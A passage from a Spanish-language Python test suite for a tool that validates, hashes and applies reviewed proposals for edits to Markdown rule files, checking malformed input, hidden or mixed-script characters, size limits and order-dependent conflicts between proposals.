                self.assertIn('fuera de la base', r.stderr)

    def test_llaves_de_mas_de_menos_o_repetidas(self):
        base = entrada(agregar())
        sin = lambda d, k: {x: y for x, y in d.items() if x != k}
        casos = {
            'entrada con una llave de más': (entrada(agregar(), nota='x'), 'una entrada lleva'),
            'sin recomienda': (sin(base, 'recomienda'), '`recomienda`'),
            'recomienda otra cosa': (entrada(agregar(), recomienda='aprobado'), '`recomienda`'),
            'sin motivo': (sin(base, 'motivo'), 'el motivo'),
            'sin cambios': (sin(base, 'cambios'), '`cambios` es una lista'),
            'cambios que no es lista': (entrada(cambios=agregar()), '`cambios` es una lista'),
            'aprobar sin cambios': (entrada(), 'no puede ir vacía'),
            'el viejo `lugar`': (entrada(agregar(lugar='al final')), 'este trae'),
            'solución con `archivo`': (entrada({**solucion(2), 'archivo': CAT}), 'este trae'),
            'agregar sin contenido': (entrada({'tipo': 'agregar', 'archivo': X}), 'este trae'),
            'reemplazar sin después': (entrada({'tipo': 'reemplazar', 'archivo': X, 'antes': '- Leer.'}), 'este trae'),
            'solución sin síntoma': (entrada(sin(solucion(2), 'sintoma')), 'este trae'),
            'cambio sin tipo': (entrada(sin(agregar(), 'tipo')), 'no conozco'),
            'tipo desconocido': (entrada({**agregar(), 'tipo': 'borrar'}), 'no conozco'),
            '`nueva` en false': (entrada(agregar(seccion='Nunca', nueva=False)), '`nueva`'),
            '`nueva` sin sección': (entrada(agregar(nueva=True)), '`nueva`'),
            'contenido vacío': (entrada(agregar('  ')), 'está vacío'),
            'contenido con espacio al final': (entrada(agregar('- a ')), 'está vacío'),
            'sección en dos renglones': (entrada(agregar(seccion='Nun\nca')), 'un solo renglón'),
            'síntoma con raya de tabla': (entrada(solucion(2, sintoma='a | b')), '«|»'),
        }
        for nombre, (e, motivo) in casos.items():
            with self.subTest(caso=nombre):
                self.texto_se_niega({'a': e}, motivo)
        una = json.dumps(base)
        crudos = {
            'dos propuestas con el mismo id': f'{{"entradas": {{"a": {una}, "a": {una}}}}}',
            'dos motivos': '{"entradas": {"a": ' + una.replace('"motivo"', '"motivo": "otro", "motivo"') + '}}',
            'dos contenidos en un cambio': '{"entradas": {"a": ' + una.replace('"contenido"', '"contenido": "x", "contenido"') + '}}',
            'dos veces entradas': f'{{"entradas": {{}}, "entradas": {{"a": {una}}}}}',
        }
        for nombre, crudo in crudos.items():
            with self.subTest(caso=nombre):
                self.texto_se_niega(None, 'dos veces la misma llave', crudo=crudo)
        for nombre, crudo, motivo in (('algo más que entradas', f'{{"entradas": {{}}, "x": 1}}', 'y nada más'),
                                      ('entradas en lista', '{"entradas": []}', 'y nada más'),
                                      ('JSON a medias', '{"entradas": {"a": ', 'no es un JSON completo')):
            with self.subTest(caso=nombre):
                self.texto_se_niega(None, motivo, crudo=crudo)

    def test_el_motivo_de_400_entra_y_el_de_401_no(self):
        for nombre, motivo in (('400', 'm' * 400), ('400 con espacios alrededor', '  ' + 'm' * 400 + '  '), ('una letra', 'm')):
            with self.subTest(motivo=nombre):
                self.texto_acepta({'a': entrada(agregar(), motivo=motivo)})
        for nombre, motivo in (('401', 'm' * 401), ('vacío', ''), ('solo espacios', '   '), ('un número', 5), ('nada', None)):
            with self.subTest(motivo=nombre):
                self.texto_se_niega({'a': entrada(agregar(), motivo=motivo)}, 'el motivo va de 1 a 400')
        with self.subTest('un relato sin cambios'):
            self.texto_acepta({'a': entrada(recomienda='luego')})
            self.assertIsNone(self.leer_repaso()['a']['texto'])

    def test_los_nombres_mal_formados_se_rechazan(self):
        bueno = {'nombre': 'n' * 120, 'comprobado': False, 'como': 'c' * 300}
        self.texto_acepta({'a': entrada(agregar(), nombres=[bueno])})
        malos = {'no es objeto': 'npm', 'sin como': {'nombre': 'a', 'comprobado': True}, 'con otra llave': {**bueno, 'x': 1},
                 'comprobado en letras': {**bueno, 'comprobado': 'si'}, 'comprobado 1': {**bueno, 'comprobado': 1},
                 'nombre vacío': {**bueno, 'nombre': ' '}, 'nombre de 121': {**bueno, 'nombre': 'n' * 121},
                 'como de 301': {**bueno, 'como': 'c' * 301}, 'nombre número': {**bueno, 'nombre': 5}}
        for nombre, n in malos.items():
            with self.subTest(caso=nombre):
                self.texto_se_niega({'a': entrada(agregar(), nombres=[bueno, n])}, 'cada nombre lleva')

    def test_una_forma_que_no_entiende_la_detiene_con_su_motivo_y_no_con_un_tropiezo(self):
        # Un volcado de Python (TypeError o AttributeError) no diría «ALTO:» ni de qué propuesta es.
        for nombre, e in (('`nombres` es un número', entrada(agregar(), nombres=5)),
                          ('`nombres` es true', entrada(agregar(), nombres=True)),
                          ('`tipo` es una lista', entrada({**agregar(), 'tipo': []}))):
            with self.subTest(caso=nombre):
                self.texto_se_niega({'a': e}, '')
        with self.subTest(caso='`texto` es un número al preparar'):
            self.guardar_repaso({'a': entrada(agregar(), texto=5)})
            self.se_detiene(self.preparar({}, 'a=' + '0' * 32), 'a')

    def test_letras_que_no_se_ven_o_de_otro_alfabeto_en_cualquier_campo(self):
        campos = {
            'contenido': lambda t: agregar(f'- {t}'), 'antes': lambda t: cambiar(f'- {t}', '- Ver.'),
            'despues': lambda t: cambiar('- Leer.', f'- {t}'), 'seccion': lambda t: agregar(seccion=t, nueva=True),
            'tras': lambda t: agregar(tras=t), 'sintoma': lambda t: solucion(2, sintoma=t), 'tema': lambda t: solucion(2, t),
        }
        for campo, hacer in campos.items():
            with self.subTest(campo=campo):
                self.texto_se_niega({'a': entrada(hacer('uno\u200bdos'))}, 'caracteres que no se ven')
        for nombre, t, motivo in (('tachada', 'no\u0336', 'que tapan'), ('tres signos encimados', 'a\u0301\u0302\u0303', 'que tapan'),
                                  ('encerrada en un círculo', 'a\u20dd', 'que tapan'), ('cruzada por una tilde', 'o\u0334', 'que tapan'),
                                  ('un signo de otro alfabeto', 'a\u05b4', 'que tapan'),
                                  ('una a cirílica', 'p\u0430gar', 'otro alfabeto'), ('ancha', '\uff41pt', 'otro alfabeto'),
                                  ('griega pegada a las nuestras', '\u0394t', 'otro alfabeto'),
                                  ('palabra griega', '\u03b1\u03b2', 'otro alfabeto'), ('hebreo', '\u05d0', 'otro alfabeto'),
                                  ('un número de adorno', '\U0001d7d8', 'que tapan'), ('un signo antiguo', '\U00010101', 'que tapan')):
            with self.subTest(caso=nombre):
                self.texto_se_niega({'a': entrada(agregar(f'- {t}'))}, motivo)
        with self.subTest('lo que sí vale'):
            self.texto_acepta({'a': entrada(agregar('- Año, pingüino, façade, \u0394 y \u03bb sueltas, 2 \u00d7 3, \U0001f44d'))})

    def test_un_cambio_dos_veces_en_la_misma_propuesta_se_rechaza(self):
        self.texto_se_niega({'a': entrada(agregar(), agregar())}, 'dos veces el mismo cambio')

    def test_el_titulo_en_llano_es_opcional_y_de_un_renglon(self):
        for titulo in ('Que ningún agente baje programas sin avisar', 'a' * 110):
            with self.subTest(titulo=titulo):
                self.assertEqual(self.con_texto({'a': entrada(agregar(), titulo=titulo)})['a']['titulo'], titulo)
        for titulo in ('', '   ', 'a' * 111, 'Con `código`', 'Dos\nrenglones', 5, None, 'ho\u200bla'):
            with self.subTest(titulo=titulo):
                self.texto_se_niega({'a': entrada(agregar(), titulo=titulo)}, '`titulo` es un renglón de 1 a 110 letras')

    def test_un_motivo_que_no_se_ve_se_rechaza(self):
        for motivo in ('\u200b', 'Gana\u202e orden', '\u2800'):
            with self.subTest(ascii(motivo)):
                self.texto_se_niega({'a': entrada(agregar(), motivo=motivo)}, 'todas visibles')

    def test_los_huecos_grandes(self):
        for nombre, t in (('tres renglones sin letras', 'a\n\n\n\nb'), ('20 espacios', 'a' + ' ' * 20 + 'b'),
                          ('tres rayas', 'a\n---\n***\n|\nb')):
            with self.subTest(vale=nombre):
                self.texto_acepta({'a': entrada(agregar(t))})
        for nombre, t in (('cuatro renglones vacíos', 'a\n\n\n\n\nb'), ('cuatro de puros signos', 'a\n---\n***\n|\n.\nb'),
                          ('21 espacios', 'a' + ' ' * 21 + 'b'), ('21 tabuladores', 'a' + '\t' * 21 + 'b')):
            with self.subTest(caso=nombre):
                self.texto_se_niega({'a': entrada(agregar(t))}, 'huecos grandes')

    def test_12000_letras_entran_y_12001_no_contando_como_el_panel(self):
        # El panel cuenta unidades UTF-16: cada emoji de estos vale dos.
        cabeza = len(f'En `{X}`, al final:\n\n')
        justo = '\U0001f600' * 1000 + 'a' * (12_000 - cabeza - 2000)
        e = self.con_texto({'a': entrada(agregar(justo))})
        self.assertEqual(len(e['a']['texto'].encode('utf-16-le')) // 2, 12_000)
        self.preparado(e)
        self.texto_se_niega({'a': entrada(agregar(justo + 'a'))}, 'demasiado largo')
        self.nueva_salida()
        self.se_detiene(self.preparar(self.a_mano({'a': entrada(agregar(justo + 'a'))})), 'demasiado largo')

    def test_200_renglones_entran_y_201_no(self):
        renglones = lambda n: '\n'.join(['- a'] * (n - 2))  # los otros dos son el anuncio y su renglón en blanco
        e = self.con_texto({'a': entrada(agregar(renglones(200)))})
        self.assertEqual(len(e['a']['texto'].split('\n')), 200)
        self.texto_se_niega({'a': entrada(agregar(renglones(201)))}, 'demasiado largo')

    def test_cambios_que_no_se_pueden_aplicar_solos_o_juntos(self):
        nuevo = crear('reglas\\n.md', '# N')
        casos = {
            'b solo no se puede: el archivo lo crea a': (
                {'a': entrada(nuevo), 'b': entrada(agregar('- b', 'reglas\\n.md'))}, 'no existe'),
            'cada uno sí y juntos no: cambian lo mismo': (
                {'a': entrada(cambiar('- Leer.', '- Ver.')), 'b': entrada(cambiar('- Leer.', '- Mirar.'))}, 'a y b cambian el mismo lugar'),
            'cada uno sí y juntos no: dos comienzos': (
                {'a': entrada(nuevo), 'b': entrada(crear('reglas\\n.md', '# Otro'))}, 'empieza de otra manera'),
            'una de «descartar» también tiene que poder': (
                {'a': entrada(cambiar('- No está.', '- Ver.'), recomienda='descartar')}, 'tiene que haber una'),
            'deja una cerca de código abierta': ({'a': entrada(agregar('```\ncodigo'))}, 'cerca de código sin cerrar'),
        }
        for nombre, (e, motivo) in casos.items():
            with self.subTest(caso=nombre):
                self.texto_se_niega(e, motivo)
        with self.subTest('el texto es corto pero el archivo queda con huecos'):
            self.sembrar('reglas\\rayas.md', 'a\n\n---\n')
            self.texto_se_niega({'a': entrada(agregar('***', 'reglas\\rayas.md'))}, 'huecos grandes')
        self.assertEqual(foto(self.bt), self.antes)

    def test_la_clave_que_dice_es_la_de_lo_que_quedo_escrito(self):
        self.guardar_repaso({'a': entrada(agregar('- ñandú'))})
        r = self.correr('texto', self.repaso)
        self.assertEqual(r.returncode, 0, r.stderr)
        clave = huella(bytes_de(self.repaso).decode('utf-8'))[:8]
        self.assertIn(f'Dile al piloto: repaso repaso.json, clave {clave}.', r.stdout)
        self.assertFalse(os.path.exists(f'{self.repaso}.a-medias'))
        e = self.leer_repaso()
        self.preparado(e, opciones=[f'--clave={clave}'])

    def test_dice_que_falta_y_que_sobra_frente_al_buzon(self):
        for relativa in ('a.md', 'falta.md', 'proyecto\\b.md', 'proyecto\\falta-dentro.md', 'plantilla.md', 'nota.txt',
                         '_revision\\no.md', '_curacion\\no.md', 'descartadas\\no.md', 'proyecto\\hondo\\no.md'):
            escribir(os.path.join(self.bt, 'buzon', relativa), 'x')
        self.antes = foto(self.bt)
        self.guardar_repaso({q: entrada(agregar(f'- {i}')) for i, q in enumerate(['a', 'proyecto/b', 'sobra'])})
        r = self.correr('texto', self.repaso)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn('Siguen en el buzón y no están en el repaso: falta, proyecto/falta-dentro\n', r.stdout)
        self.assertIn('Ya no están en el buzón: sobra\n', r.stdout)
        self.assertEqual(foto(self.bt), self.antes)

    def test_si_no_puede_escribir_el_repaso_no_deja_restos(self):
        # Un «sustituto» suelto en el motivo (no es texto de verdad) o un repaso de solo lectura lo detienen a
        # media escritura: podría quedar `repaso.json.a-medias` junto al repaso.
        with self.subTest(caso='una letra que no se puede guardar en el motivo'):
            self.guardar_repaso({'a': entrada(agregar(), motivo='m\ud800')})
            self.assertNotEqual(self.texto_sin_cambiar_nada(self.repaso).returncode, 0)
        with self.subTest(caso='el repaso es de solo lectura'):
            self.repaso = os.path.join(self.raiz, 'fijo.json')
            self.guardar_repaso({'a': entrada(agregar())})
            os.chmod(self.repaso, 0o444)
            self.addCleanup(os.chmod, self.repaso, 0o666)
            self.assertNotEqual(self.texto_sin_cambiar_nada(self.repaso).returncode, 0)


# ---------- c. Preparar ----------
class LaHuella(Base):
    def setUp(self):
        super().setUp()
        self.e = self.con_texto({'a': entrada(agregar('- uno')), 'b': entrada(agregar('- dos'))})

    def test_se_detiene_si_la_huella_no_es_la_de_ese_texto(self):
        buena = huella(self.e['a']['texto'])
        malas = {'ceros': '0' * 32, 'corta': buena[:-1], 'larga': buena + '0', 'en mayúsculas': buena.upper(), 'vacía': '',
                 'de otra propuesta': huella(self.e['b']['texto'])}
        for nombre, mala in malas.items():
            with self.subTest(huella=nombre):
                self.se_detiene(self.preparar(self.e, f'a={mala}'), 'la huella no coincide')
        for nombre, pedidas in (('una mal', ('a=0', f'a={buena}')), ('las dos bien', (f'a={buena}', f'a={buena}'))):
            with self.subTest(la_misma_dos_veces=nombre):
                self.se_detiene(self.preparar(self.e, *pedidas), 'a está pedida dos veces')

    def test_sin_texto_o_sin_cambios_dice_que_falta(self):
        self.e['c'] = {**entrada(recomienda='luego'), 'texto': None}
        self.guardar_repaso(self.e)
        self.se_detiene(self.preparar(self.e, f"c={huella('')}"), 'c: no trae nada que aplicar')
        del self.e['b']['texto']
        self.guardar_repaso(self.e)
        for r in (self.preparar(self.e, f"a={huella(self.e['a']['texto'])}"), self.correr('ensayar', self.repaso, self.salida)):
            self.se_detiene(r, 'b: le falta su texto. Corre primero la orden `texto`')

    def test_exige_cada_propuesta_con_su_id_y_su_huella(self):
        a = f"a={huella(self.e['a']['texto'])}"
        casos = {'sin ninguna': ((), 'di qué propuestas'), 'falta la huella': (('a',), 'le falta su huella'),
                 'una sin huella entre buenas': ((a, 'b'), 'le falta su huella'),
                 'no está en el repaso': ((f"c={huella(self.e['a']['texto'])}",), 'no está en el repaso')}
        for nombre, (pedidas, motivo) in casos.items():
            with self.subTest(caso=nombre):
                self.se_detiene(self.correr('preparar', self.repaso, self.salida, *pedidas), motivo)

    def test_ensayar_lo_aplica_todo_sin_aprobacion_y_lo_dice(self):
        r = self.correr('ensayar', self.repaso, self.salida)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn('ENSAYO', r.stdout)
        self.assertIn('- uno', self.resultado())
        self.assertIn('- dos', self.resultado())
        # Sin --todo no enseña los renglones; con --todo, cada uno.
        self.assertNotIn('+- uno', r.stdout)
        self.nueva_salida()
        r = self.preparado(self.e, opciones=['--todo'])
        self.assertNotIn('ENSAYO', r.stdout)
        self.assertIn('+- uno', r.stdout)
        self.assertIn('+- dos', r.stdout)
        self.assertIn('2 propuestas, 1 archivos', r.stdout)
        self.assertEqual(foto(self.bt), self.antes)

    def test_la_clave_detiene_un_repaso_que_no_es_el_suyo(self):
        clave = huella(bytes_de(self.repaso).decode('utf-8'))[:8]
        for nombre, opciones in (('otra', ['--clave=00000000']), ('vacía', ['--clave=']), ('a medias', [f'--clave={clave[:7]}'])):
            with self.subTest(clave=nombre):
                self.se_detiene(self.preparar(self.e, opciones=opciones), 'la clave de este repaso es')
        for nombre, opciones in (('dos claves, la primera buena', [f'--clave={clave}', '--clave=00000000']),
                                 ('opción que no hay', ['--forzar'])):
            with self.subTest(opciones=nombre):
                self.assertNotEqual(self.preparar(self.e, opciones=opciones).returncode, 0)
                self.nada_escrito()
        with self.subTest('alguien reescribió el repaso después'):
            self.e['a']['motivo'] = 'Otro motivo.'
            self.guardar_repaso(self.e)
            self.se_detiene(self.preparar(self.e, opciones=[f'--clave={clave}']), 'la clave de este repaso es')


    def test_un_texto_tocado_a_mano_con_medio_caracter(self):
        self.guardar_repaso({'a': entrada(agregar(), texto='\ud800')})
        self.se_detiene(self.correr('preparar', self.repaso, self.salida, 'a=0'), 'la huella no coincide')


class ElOrdenYLoRepetido(Base):
    def test_aplica_en_el_orden_del_repaso_y_no_en_el_de_los_ids_pedidos(self):
        e = self.con_texto({'z': entrada(agregar('- primero')), 'a': entrada(agregar('- segundo'))})
        self.preparado(e, *reversed(self.pedidas(e)))
        self.assertLess(self.resultado().index('- primero'), self.resultado().index('- segundo'))

    def test_un_cambio_repetido_en_dos_propuestas_entra_una_vez(self):
        repetido = cambiar('- Leer.', '- Leer. Y anotar.')
        e = self.con_texto({'a': entrada(repetido), 'b': entrada(repetido, agregar('- otro')),
                            'c': entrada(agregar('- otro'))})
        self.preparado(e)
        self.assertEqual(self.resultado().count('Y anotar.'), 1)
        self.assertEqual(self.resultado().count('- otro'), 1)


LOS_CUATRO = {
    'a': entrada(agregar('- Avisar.', seccion='Permitido')),
    'b': entrada(crear('reglas\\n.md', '# Nuevo\n\n' + 'palabra ' * 30 + 'fin')),
    'c': entrada(cambiar('- Borrar sin preguntar.', '- Borrar solo con permiso.')),
    'd': entrada(solucion(2)),
}


class YaEstaba(Base):
    def test_sobre_un_bt_que_ya_lo_tiene_avisa_de_los_cuatro_tipos_y_no_cambia_nada(self):
        e = self.con_texto(LOS_CUATRO)
        self.preparado(e)
        shutil.copytree(self.salida, self.bt, dirs_exist_ok=True)  # como si él lo hubiera aplicado
        self.antes = foto(self.bt)
        self.nueva_salida()
        r = self.preparado(e)
        for aviso in ('Ya estaba. a: reglas\\x.md ya lo decía', 'Ya estaba. b: reglas\\n.md ya existía',
                      'Ya estaba. c: reglas\\x.md ya decía lo nuevo', 'Ya estaba. d: la RED-2 ya estaba'):
            with self.subTest(aviso=aviso):
                self.assertIn(aviso, r.stdout)
        self.assertIn('4 propuestas, 0 archivos', r.stdout)
        self.assertEqual(self.salieron(), [])

    def test_volver_a_preparar_lo_que_solo_alarga_un_renglon_no_lo_repite(self):
        # Lo nuevo contiene lo viejo (añadir una frase al final): reemplazar otra vez, sobre un BT que ya lo tiene,
        # dejaría «Y anotar. Y anotar.», sin ningún aviso.
        e = self.con_texto({'a': entrada(cambiar('- Leer.', '- Leer. Y anotar.'))})
        self.sembrar(X, REGLAS.replace('- Leer.', '- Leer. Y anotar.'), crlf=True)
        r = self.preparado(e)
        queda = self.resultado() if self.salieron() else REGLAS.replace('- Leer.', '- Leer. Y anotar.')
        self.assertEqual(queda.count('Y anotar.'), 1, r.stdout)

    def test_reemplazar_lo_que_no_esta_se_detiene_aunque_lo_nuevo_salga_en_otra_parte(self):
        # Que las palabras de `despues` estén en cualquier lugar del archivo no basta para decir «ya decía lo nuevo» y
        # seguir: si `antes` nunca estuvo, lo aprobado no entraría.
        for nombre, c in (('una palabra que sale en otro lado', cambiar('- Nunca estuvo.', 'Leer.')),
                          ('quitar una condición', cambiar('- Borrar sin preguntar nunca jamás.', 'sin preguntar.'))):
            with self.subTest(caso=nombre):
                self.se_detiene(self.preparar(self.a_mano({'a': entrada(c)})), 'tiene que haber una')

    def test_el_mismo_renglon_en_otra_seccion_no_cuenta_como_ya_puesto(self):
        # Si el cambio se saltara porque el renglón ya está en otra parte del archivo, el piloto aprobaría «al final de
        # «Nunca»» y no entraría nada.
        casos = {'ya está en otra sección': {'a': entrada(agregar('- Leer.', seccion='Nunca'))},
                 'dos propuestas, dos secciones': {'a': entrada(agregar('- Avisar.', seccion='Permitido')),
                                                   'b': entrada(agregar('- Avisar.', seccion='Nunca'))}}
        for nombre, e in casos.items():
            with self.subTest(caso=nombre):
                self.nueva_salida()
                e = self.con_texto(e)
                r = self.preparado(e)
                renglon = e[list(e)[-1]]['cambios'][0]['contenido']
                nunca = self.resultado().split('## Nunca')[1] if self.salieron() else ''
                self.assertIn(renglon, nunca, 'lo aprobado no entró: ' + r.stdout)

    def test_al_armar_el_repaso_nada_puede_estar_ya_en_bt(self):
        self.preparado(self.con_texto(LOS_CUATRO))
        self.aplicar()
        for (quien, e), motivo in zip(LOS_CUATRO.items(), ('ya lo decía', 'ya existía', 'ya decía lo nuevo', 'la RED-2 ya existe')):
            with self.subTest(cambio=e['cambios'][0]['tipo']):
                self.texto_se_niega({quien: e}, motivo)

    def test_lo_que_dos_propuestas_comparten_no_estorba_si_una_se_aplica_antes(self):
        # Aprueba una lección hoy y otra mañana, con el mismo repaso: las dos crean el archivo y ponen su renglón en la lista.
        archivo = crear('reglas\\n.md', '# Lecciones\n\nDe diciembre.')
        leccion = lambda t: entrada(archivo, agregar('- n.md', seccion='Permitido'), agregar(t, 'reglas\\n.md', seccion='Lo que pasó', nueva=True))
        e = self.con_texto({'a': leccion('- La una.'), 'b': leccion('- La dos.')})
        self.preparado(e, self.pedidas(e)[0])
        self.aplicar()
        r = self.preparado(e, self.pedidas(e)[1])
        self.assertEqual(self.salieron(), ['reglas\\n.md'])
        self.assertEqual(self.resultado('reglas\\n.md'), '# Lecciones\n\nDe diciembre.\n\n## Lo que pasó\n\n- La una.\n- La dos.\n')
        for aviso in ('reglas\\n.md ya existía', 'reglas\\x.md ya lo decía', 'la sección «Lo que pasó» de reglas\\n.md ya existía'):
            self.assertIn(f'Ya estaba. b: {aviso}', r.stdout)

    def test_un_antes_mal_copiado_no_se_da_por_hecho(self):
        # En BT va en dos renglones. Lo que deja el recorte ya estaba, y parecía hecho: no se borraba nada.
        self.sembrar('reglas\\r.md', '# R\n\nMáximo dos rondas de revisión.\nSi no alcanza, se detiene y avisa.\n')
        c = cambiar('Máximo dos rondas de revisión. Si no alcanza, se detiene y avisa.', 'Máximo dos rondas de revisión.', 'reglas\\r.md')
        self.texto_se_niega({'a': entrada(c)}, 'hay 0 veces')
        # Al preparar no importa dónde se corta el renglón: se hace, no se da por hecho.
        r = self.preparado(self.a_mano({'a': entrada(c)}))
        self.assertNotIn('Ya estaba', r.stdout)
        self.assertEqual(self.resultado('reglas\\r.md'), '# R\n\nMáximo dos rondas de revisión.\n')

    def test_avisa_de_las_carpetas_sin_aplicar_que_traen_los_mismos_archivos(self):
        e = self.con_texto({'a': entrada(agregar())})
        escribir(os.path.join(self.bt, 'buzon', '_curacion', '2026-12-20', 'reglas', 'x.md'), 'pendiente')
        shutil.copytree(os.path.join(self.bt, 'reglas'), os.path.join(self.bt, 'buzon', '_curacion', '2026-12-21', 'reglas'))
        escribir(os.path.join(self.bt, 'buzon', '_curacion', '2026-12-22', 'reglas', 'otro.md'), 'de otro archivo')
        self.antes = foto(self.bt)
        r = self.preparado(e)
        self.assertIn('OJO: buzon\\_curacion\\2026-12-20 trae cambios sin aplicar', r.stdout)
        self.assertNotIn('2026-12-21', r.stdout, 'esa ya está aplicada')
        self.assertNotIn('2026-12-22', r.stdout, 'esa no trae los mismos archivos')
        self.assertEqual(foto(self.bt), self.antes)


class Tandas(Base):
    LARGO = '# R\n\nAntes de publicar se revisa la lista de pendientes con calma y se anota cada uno en la bitácora del día.\n'
    CALMA = cambiar('con calma', 'con mucha calma y con tiempo de sobra')
    APUNTA = cambiar('se anota cada uno en la bitácora del día.', 'se apunta.')

    def test_la_misma_correccion_en_dos_propuestas_aprobadas_una_despues_de_otra(self):
        self.sembrar(X, '# R\n\nMáximo dos rondas de revisión.\n')
        c = cambiar('dos rondas', 'tres rondas')
        _, r = self.tandas({'a': entrada(c), 'b': entrada(c, agregar('- Otra cosa.'))}, ('a',), ('b',))
        self.assertIn('Ya estaba. b: reglas\\x.md ya decía lo nuevo', r.stdout)
        self.assertEqual(self.en_bt(), '# R\n\nMáximo tres rondas de revisión.\n\n- Otra cosa.\n')

    def test_el_mismo_recorte_en_dos_propuestas(self):
        self.sembrar(X, '# R\n\nMáximo dos rondas, sin excepción.\n')
        c = cambiar('dos rondas, sin excepción.', 'dos rondas.')
        self.tandas({'a': entrada(c), 'b': entrada(c, agregar('- Otra cosa.'))}, ('a',), ('b',))
        self.assertEqual(self.en_bt(), '# R\n\nMáximo dos rondas.\n\n- Otra cosa.\n')

    def test_dos_lugares_del_mismo_renglon_una_despues_de_otra(self):
        self.sembrar(X, self.LARGO)
        self.tandas({'b': entrada(self.APUNTA), 'a': entrada(self.CALMA)}, ('a',), ('b',))
        self.assertEqual(' '.join(self.en_bt().split()),
                         '# R Antes de publicar se revisa la lista de pendientes con mucha calma y con tiempo de sobra y se apunta.')

    def test_dos_lugares_del_mismo_renglon_en_el_otro_orden_del_repaso(self):
        self.sembrar(X, self.LARGO)
        self.texto_acepta({'a': entrada(self.CALMA), 'b': entrada(self.APUNTA)})

    def test_tras_un_renglon_que_otra_aprobada_antes_alargo(self):
        self.sembrar(X, '# R\n\nLa revisión se hace al terminar cada módulo y la anota quien la hizo en la bitácora.\n\nFin.\n')
        self.tandas({'a': entrada(agregar('- Nota nueva.', tras='La revisión se hace')),
                     'b': entrada(cambiar('en la bitácora.', 'en la bitácora del proyecto, con la fecha y lo que encontró.'))},
                    ('b',), ('a',))
        self.assertIn('que encontró.\n\n- Nota nueva.\n\nFin.', self.en_bt())

    def test_tras_cuando_otra_aprobada_antes_agrego_un_renglon_que_empieza_igual(self):
        self.sembrar(X, '# R\n\n## S\n\n- Por cada acción: se comprueba.\n- Último.\n')
        self.tandas({'a': entrada(agregar('- Se anota la hora.', tras='- Por cada')),
                     'b': entrada(agregar('- Por cada pantalla: se mira en el teléfono.', seccion='S'))}, ('b',), ('a',))
        self.assertIn('se comprueba.\n- Se anota la hora.\n- Último.', self.en_bt())

    def test_reemplazo_cuando_otra_aprobada_antes_agrego_una_cita_de_lo_de_antes(self):
        self.sembrar(X, '# R\n\nMáximo dos rondas.\n\n## Notas\n\n- Algo.\n')
        e, _ = self.tandas({'b': entrada(cambiar('Máximo dos rondas', 'Máximo tres rondas')),
                            'a': entrada(agregar('- Antes se decía «Máximo dos rondas».', seccion='Notas'))}, ('a',), ('b',))
        self.assertIn('# R\n\nMáximo tres rondas.', self.en_bt())
        self.assertIn('«Máximo dos rondas»', self.en_bt())
        # Pedida otra vez, ya aplicada: no puede cambiar la cita creyendo que es su lugar.
        self.se_detiene(self.preparar(e, self.pedidas(e)[0]), 'revisa si ya entró')

    def test_lo_de_varios_titulos_no_se_repite(self):
        c = agregar('## Uno\n\n- a\n\n## Dos\n\n- b')
        _, r = self.tandas({'a': entrada(c), 'b': entrada(c, agregar('- c', seccion='Nunca'))}, ('a',), ('b',))
        self.assertIn('ya lo decía', r.stdout)
        self.assertEqual(self.en_bt().count('## Dos'), 1)

    def test_si_un_orden_se_detiene_se_dice_que_vayan_juntas(self):
        e = {'a': entrada(agregar('- Anotar.', tras='- Leer.')), 'b': entrada(cambiar('- Leer.', '- Ver.'))}
        self.texto_se_niega(e, 'a y b no se pueden aprobar por separado: a: en reglas\\x.md hay 0 renglones que empiezan con '
                               '«- Leer.», y tiene que haber uno. Junta las dos en una')

    def test_lo_mismo_al_final_en_dos_propuestas_aunque_una_abra_otra_seccion_debajo(self):
        fin = agregar('- Guardar.')
        _, r = self.tandas({'p': entrada(fin), 'q': entrada(fin, agregar('- Borrar la copia.', seccion='Aparte', nueva=True))}, ('q',), ('p',))
        self.assertIn('Ya estaba. p: reglas\\x.md ya lo decía', r.stdout)
        self.assertEqual(self.en_bt().count('- Guardar.'), 1)

    def test_si_los_dos_ordenes_no_dan_lo_mismo_se_detiene_nombrando_a_las_dos(self):
        e = {'p': entrada(agregar('## Aparte\n\n- Guardar.')), 'q': entrada(agregar('- Borrar la copia.', seccion='Aparte', nueva=True))}
        self.texto_se_niega(e, 'p y q no se pueden aprobar por separado: según cuál apruebe primero, reglas\\x.md queda distinto')

    def test_una_regla_no_puede_quedar_bajo_otro_titulo_segun_el_orden(self):
        # Aprobada después de la otra, «Publicar sin avisar» quedaba entre lo permitido.
        regla = agregar('- Publicar sin avisar.', seccion='Nunca')
        otras = {
            'un subtítulo': agregar('### Excepciones, se puede\n\n- Borrar temporales.', seccion='Nunca'),
            'una frase con dos puntos': agregar('Esto sí se puede sin preguntar:\n\n- Borrar temporales.', seccion='Nunca'),
            'una frase de dos renglones': agregar('Esto sí se puede\nsin preguntar:\n- Borrar temporales.', seccion='Nunca'),
            'un rótulo en negritas': agregar('**Excepciones**\n\n- Borrar temporales.', seccion='Nunca'),
            'un rótulo con dos puntos': agregar('**Se puede sin preguntar:**\n\n- Borrar temporales.', seccion='Nunca'),
        }
        for nombre, otra in otras.items():
            for e in ({'a': entrada(regla), 'b': entrada(otra)}, {'a': entrada(otra), 'b': entrada(regla)}):
                with self.subTest(otra=nombre, primera=list(e['a']['cambios'][0]['contenido'])[:3]):
                    self.texto_se_niega(e, 'a y b no se pueden aprobar por separado: según cuál apruebe primero')

    def test_una_regla_al_final_no_puede_quedar_bajo_la_seccion_que_abre_otra(self):
        self.texto_se_niega({'a': entrada(agregar('- Publicar sin avisar.')),
                             'b': entrada(agregar('- Ordenar carpetas.', seccion='Sin preguntar', nueva=True))},
                            'a y b no se pueden aprobar por separado: según cuál apruebe primero')

    def test_un_parrafo_no_puede_quedar_bajo_el_rotulo_de_otra(self):
        for rotulo in ('**Esto sí se puede sin preguntar:**', 'Esto sí se puede sin preguntar:'):
            with self.subTest(rotulo):
                self.texto_se_niega({'a': entrada(agregar('Publicar en producción.', seccion='Nunca')),
                                     'b': entrada(agregar(f'{rotulo}\n\nBorrar temporales.', seccion='Nunca'))},
                                    'a y b no se pueden aprobar por separado: según cuál apruebe primero')

    def test_un_subtitulo_no_puede_quedar_bajo_otra_seccion(self):
        self.texto_se_niega({'a': entrada(agregar('- Borrar bases.', seccion='Prohibido', nueva=True)),
                             'b': entrada(agregar('### Guiones\n\n- Correrlos sin leerlos.'))},
                            'a y b no se pueden aprobar por separado: según cuál apruebe primero')

    def test_dos_rotulos_con_lo_suyo_se_pueden_aprobar_en_cualquier_orden(self):
